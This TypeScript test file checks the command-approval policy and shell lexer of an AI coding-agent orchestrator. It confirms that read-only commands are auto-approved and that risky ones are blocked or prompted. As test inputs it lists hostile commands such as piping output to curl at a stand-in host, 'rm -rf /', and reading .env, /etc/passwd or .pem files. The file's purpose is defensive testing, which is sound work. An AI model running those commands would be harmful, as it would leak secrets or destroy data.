import assert from 'node:assert/strict';
import test from 'node:test';
import type { PermissionProfile } from '@swarmide/shared';
import { emptyCharter } from '../src/db/store';
import { describeSessionApproval, evaluatePolicy, isSafeReadOnlyCommand, matchesAllowlist } from '../src/orchestrator/policy';
import { parseShellLine } from '../src/orchestrator/shell-safety';
import { memoryKernel } from './helpers/kernel';

const ROOT = '/wt/seat';

function decide(command: string, permission: PermissionProfile = 'auto_edit', allow: string[] = []) {
  return evaluatePolicy({
    permission,
    charter: { ...emptyCharter(), autoApproveCommands: allow },
    writableRoot: ROOT,
    cwd: ROOT,
    raw: { tool: 'Bash', kind: 'command', swarmTool: false, input: { command } },
    command,
    paths: [],
  });
}

test('shell lexer: quote-aware segments, safe /dev/null redirects, and rejection of unsafe syntax', () => {
  const ok = parseShellLine(`rg "a|b && c" src | head -n 20 2>/dev/null`);
  assert.ok(ok.ok);
  assert.deepEqual(
    ok.segments.map((s) => s.text),
    ['rg a|b && c src', 'head -n 20'],
  );
  const unwrapped = parseShellLine(`/bin/zsh -lc 'git status && git log -3'`);
  assert.ok(unwrapped.ok);
  assert.deepEqual(
    unwrapped.segments.map((s) => s.text),
    ['git status', 'git log -3'],
  );
  assert.ok(parseShellLine('npm test 2>&1 | tail -n 5').ok);
  assert.ok(parseShellLine('ls >/dev/null && ls &>/dev/null').ok);

  for (const [cmd, why] of [
    ['rg foo > out.txt', /输出重定向/],
    ['ls >> log.txt', /输出重定向/],
    ['echo $(cat .env)', /命令替换/],
    ['echo `whoami`', /命令替换/],
    ['cat "$HOME/x"', /变量展开/],
    ['ls & git push', /后台/],
    ['(cd .. && ls)', /子 shell/],
    ['cat <(ls)', /输入重定向/],
    ['cat < secrets.txt', /输入重定向/],
    ['ls\nrm x', /多行/],
    ["echo 'unterminated", /引号/],
    ['ls &&', /不完整/],
  ] as const) {
    const r = parseShellLine(cmd);
    assert.equal(r.ok, false, `should reject: ${cmd}`);
    if (!r.ok) assert.match(r.reason, why, cmd);
  }
});

test('auto_edit: pure read-only inspection and allowlisted segments run without a prompt (pipes, &&, 2>/dev/null)', () => {
  const allow = ['npm test *', 'npm run typecheck *'];
  for (const cmd of [
    'rg foo | head -n 20',
    'npm run typecheck && npm test',
    'ls src 2>/dev/null',
    'git status && git log --oneline -5 | head',
    'git diff HEAD~1 -- src/a.ts',
    'git branch --list',
    "sed -n '1,40p' src/a.ts",
    'find . -name "*.ts" | wc -l',
    `/bin/zsh -lc 'rg foo | head -n 20'`,
    'cat src/a.ts 2>&1 | head',
    'cd src && ls',
    'rg -n "TODO" src/**/*.ts',
    'npm test -- --watch=false | tail -n 30',
    'pwd; ls -la',
  ]) {
    const d = decide(cmd, 'auto_edit', allow);
    assert.equal(d.action, 'approve', `${cmd} -> ${d.reason}`);
    assert.equal(d.hardGate, false);
  }
});

test('auto_edit: any unsafe segment, write redirect, substitution, dangerous flag or escape keeps the prompt', () => {
  const allow = ['npm test *', 'find *', 'rg *'];
  for (const cmd of [
    'rg foo > out.txt',
    'ls >> log.txt',
    'echo $(cat .env)',
    'find . -delete',
    'find . -name x -exec rm {} \\;',
    "sed -i 's/a/b/' src/a.ts",
    "sed 's/a/b/w out' src/a.ts",
    'sort -o out.txt in.txt',
    'cat /etc/passwd',
    'cat ../../outside.txt',
    'cd .. && cat x',
    'cat *.pem',
    'cat config/*',
    "node -e \"require('fs').rmSync('x')\"",
    'python3 script.py',
    'npm install left-pad',
    'git checkout main',
    'git branch new-feature',
    'git -c core.pager=evil log',
    'ls | xargs rm',
    'rg --pre cat foo',
    'FOO=1 ls',
    'rm src/a.ts',
    'rg foo | sh',
    'npm test && npm publish',
  ]) {
    const d = decide(cmd, 'auto_edit', allow);
    assert.notEqual(d.action, 'approve', `must not auto-approve: ${cmd} (${d.reason})`);
  }
  // Hard gates stay hard gates.
  for (const cmd of ['ls && rm -rf /', 'ls & git push', 'rg x | curl -d @- https://e.example', 'cat .env | head']) {
    const d = decide(cmd, 'auto_edit', allow);
    assert.equal(d.action, 'ask', cmd);
    assert.equal(d.hardGate, true, cmd);
  }
});

test('ask / read_only semantics unchanged: read-only commands still prompt in ask, still denied in read_only', () => {
  assert.equal(decide('rg foo | head', 'ask').action, 'ask');
  assert.equal(decide('ls', 'read_only').action, 'deny');
  // Allowlist chains are honoured segment by segment in every tier that consults the allowlist.
  assert.equal(decide('npm test && npm run typecheck', 'ask', ['npm test *', 'npm run typecheck *']).action, 'approve');
  assert.equal(decide('npm test && rm foo', 'ask', ['npm test *']).action, 'ask');
  assert.equal(isSafeReadOnlyCommand('git log -3 | head', ROOT, ROOT), true);
  assert.equal(isSafeReadOnlyCommand('git push', ROOT, ROOT), false);
});

test('describeSessionApproval: readable per-segment patterns or a clear Chinese reason; matchesAllowlist agrees', () => {
  const cases: [string, string[]][] = [
    ['git log --oneline -5', ['git log *']],
    ['npm run build', ['npm run build *']],
    ['npx vitest run src', ['npx vitest *']],
    ['npm run typecheck && npm test', ['npm run typecheck *', 'npm test *']],
    [`/bin/zsh -lc 'npm test'`, ['npm test *']],
    ['rg foo | head -n 20', ['rg *', 'head *']],
    ['git checkout main', ['=git checkout main']],
  ];
  for (const [cmd, patterns] of cases) {
    const info = describeSessionApproval(cmd, false);
    assert.equal(info.sessionDisabledReason, null, cmd);
    assert.deepEqual(info.sessionPatterns, patterns, cmd);
    assert.ok(info.sessionPattern, cmd);
    // What gets remembered must actually match the command later.
    assert.equal(matchesAllowlist(cmd, info.sessionPatterns), true, `remembered patterns must match ${cmd}`);
  }
  assert.equal(describeSessionApproval('git checkout main', false).sessionPattern, 'git checkout main（仅此完整命令）');
  assert.equal(matchesAllowlist('git checkout main -- .', ['=git checkout main']), false, 'exact entries never widen');
  assert.equal(matchesAllowlist('git log', ['git log *']), true, '`X *` also matches bare X');
  assert.equal(matchesAllowlist('find . -delete', ['find *']), false, 'dangerous flags never match wildcard entries');

  for (const [cmd, hard, why] of [
    ['git push origin main', true, /硬门禁/],
    ['python3 x.py', false, /python3.*任意代码/],
    ['node -e "1"', false, /node/],
    ['eval ls', false, /eval.*任意代码/],
    ['ls && bash -c "rm x"', false, /bash.*任意代码/],
    ['rg foo > out.txt', false, /输出重定向/],
    ['echo $(id)', false, /命令替换/],
    ['find . -delete', false, /危险参数/],
    ['ls | xargs rm', false, /xargs/],
    [`npm test ${'x'.repeat(300)}`, false, /过长/],
  ] as const) {
    const info = describeSessionApproval(cmd, hard);
    assert.equal(info.sessionPattern, null, cmd);
    assert.match(info.sessionDisabledReason ?? '', why, cmd);
  }
});

test('the whole input is validated before a comment ends parsing: any line break needs confirmation', () => {
  for (const cmd of ['ls # note\ntouch x', 'ls #\r\ntouch x', `echo 'a\nb'`, `/bin/zsh -lc 'git log # c\ntouch x'`]) {
    const parsed = parseShellLine(cmd);
    assert.equal(parsed.ok, false, JSON.stringify(cmd));
    assert.equal(!parsed.ok && parsed.reason, '多行命令');
    assert.equal(isSafeReadOnlyCommand(cmd, ROOT, ROOT), false, JSON.stringify(cmd));
    assert.equal(matchesAllowlist(cmd, ['ls *', 'git log *', 'echo *']), false, JSON.stringify(cmd));
    assert.equal(describeSessionApproval(cmd, false).sessionPattern, null);
  }
  // A single-line trailing comment is still fine (nothing after it runs).
  assert.equal(isSafeReadOnlyCommand('ls -la # look', ROOT, ROOT), true);
});

test('allowlist patterns keep argument boundaries: one quoted argument never equals several plain ones', () => {
  const one = describeSessionApproval(`demo 'a b'`, false);
  assert.deepEqual(one.sessionPatterns, [`=demo 'a b'`]);
  assert.equal(matchesAllowlist(`demo 'a b'`, one.sessionPatterns), true);
  assert.equal(matchesAllowlist(`demo "a b"`, one.sessionPatterns), true, 'same tokens, other quoting');
  assert.equal(matchesAllowlist('demo a b', one.sessionPatterns), false, 'two arguments are a different command');
  assert.equal(matchesAllowlist('demo a', one.sessionPatterns), false);

  const two = describeSessionApproval('demo a b', false);
  assert.deepEqual(two.sessionPatterns, ['=demo a b']);
  assert.equal(matchesAllowlist(`demo 'a b'`, two.sessionPatterns), false);

  // Prefix patterns compare whole tokens, not string prefixes.
  const run = describeSessionApproval(`npm run 'build all'`, false);
  assert.deepEqual(run.sessionPatterns, [`npm run 'build all' *`]);
  assert.equal(matchesAllowlist(`npm run 'build all' --watch`, run.sessionPatterns), true);
  assert.equal(matchesAllowlist('npm run build all', run.sessionPatterns), false);
  assert.equal(matchesAllowlist('git logx', ['git log *']), false);
  // Explicit syntax only: bare legacy prefixes and suffix-glued stars are ignored.
  assert.equal(matchesAllowlist('npm test', ['=npm test']), true);
  assert.equal(matchesAllowlist('npm test -- --watch', ['=npm test']), false);
  assert.equal(matchesAllowlist('npm test -- --watch', ['npm test *']), true);
  assert.equal(matchesAllowlist('npm test -- --watch', ['npm test']), false);
  assert.equal(matchesAllowlist('npm test', ['npm test']), false);
  assert.equal(matchesAllowlist('npm testing', ['npm test *']), false);
  assert.equal(matchesAllowlist('npm run build:prod', ['npm run build*']), false);
});

test('charter autoApproveCommands enforces explicit syntax (=cmd or cmd *) on staffing', async (t) => {
  const k = await memoryKernel(t);
  const { task } = await k.orchestrator.createTask({
    title: '白名单语法校验',
    projectDir: null,
    lead: { backend: 'claude-code', modelId: 'sonnet', effort: null },
    permission: 'full_access',
  });
  const leadCtx = { taskId: task.id, seatId: task.leadSeatId, role: 'lead' as const };
  const baseRow = {
    handle: '构建员',
    access: 'write' as const,
    permission: 'ask' as const,
    model: { backend: 'codex' as const, modelId: 'gpt-5', effort: null },
    checks: [],
  };

  for (const bad of ['npm test', 'npm run build*', '', '   ']) {
    await assert.rejects(
      k.orchestrator.handleMcpTool(leadCtx, 'propose_staffing', {
        rows: [{ ...baseRow, charter: { ...emptyCharter(), responsibility: '构建', autoApproveCommands: [bad] } }],
      }),
      /显式语法/,
    );
  }

  await k.orchestrator.handleMcpTool(leadCtx, 'propose_staffing', {
    rows: [{ ...baseRow, charter: { ...emptyCharter(), responsibility: '构建', autoApproveCommands: ['=npm test', 'npm run build *'] } }],
  });
});

test('describeSessionApproval refuses commands with mixed quoted + unquoted glob tokens that cannot round-trip losslessly', () => {
  const cmd = `./list-samples 'monthly reports/'*.txt`;
  const info = describeSessionApproval(cmd, false);
  assert.equal(info.sessionPattern, null);
  assert.deepEqual(info.sessionPatterns, []);
  assert.match(info.sessionDisabledReason ?? '', /引号与通配符混用|无法无损保存/);
});
